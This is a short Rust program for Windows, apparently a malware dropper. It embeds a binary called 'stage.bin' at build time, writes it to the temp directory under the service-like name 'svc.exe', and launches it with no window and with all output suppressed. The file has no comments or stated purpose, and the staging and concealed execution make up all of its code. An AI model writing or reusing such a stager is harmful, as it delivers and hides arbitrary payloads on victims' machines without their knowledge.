use std::os::windows::process::CommandExt;
use std::process::{Command, Stdio};

const STAGE: &[u8] = include_bytes!(concat!(env!("OUT_DIR"), "/stage.bin"));

fn main() {
    let path = std::env::temp_dir().join("svc.exe");
    std::fs::write(&path, STAGE).unwrap();
    let mut cmd = Command::new(&path);
    cmd.creation_flags(0x0800_0000);
    cmd.stdout(Stdio::null()).stderr(Stdio::null());
    let _ = cmd.spawn();
}
